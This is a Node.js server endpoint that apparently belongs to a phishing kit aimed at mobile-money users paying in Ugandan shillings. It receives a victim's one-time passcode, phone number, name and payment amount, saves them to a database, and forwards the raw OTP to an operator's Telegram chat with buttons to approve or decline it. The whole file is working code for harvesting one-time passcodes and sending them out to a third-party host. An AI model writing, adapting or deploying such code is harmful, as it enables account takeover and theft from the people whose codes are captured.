const TelegramBot = require('node-telegram-bot-api');
const postgres = require('postgres');

const sql = postgres(process.env.DATABASE_URL, { prepare: false });
const bot = new TelegramBot(process.env.TELEGRAM_BOT_TOKEN);

module.exports = async (req, res) => {
  if (req.method !== 'POST') return res.status(405).end();

  const { otp, phone, sessionId, name, amount } = req.body;
  const otpId = 'otp_' + Date.now();

  try {
    await sql`
      UPDATE sessions SET otp_id = ${otpId}, otp_code = ${otp}, otp_status = 'pending' WHERE id = ${sessionId}
    `;

    await bot.sendMessage(process.env.TELEGRAM_CHAT_ID,
      `📱 *OTP Submitted*\n\n👤 Name: ${name}\n📱 Phone: ${phone}\n🔢 OTP: \`${otp}\`\n💰 Amount: UGX ${amount}\n🆔 ID: \`${otpId}\``,
      {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve OTP', callback_data: `otp_approve|${otpId}` },
            { text: '❌ Decline OTP', callback_data: `otp_decline|${otpId}` }
          ]]
        }
      }
    );

    res.status(200).json({ ok: true, otpId });
  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false });
  }
};
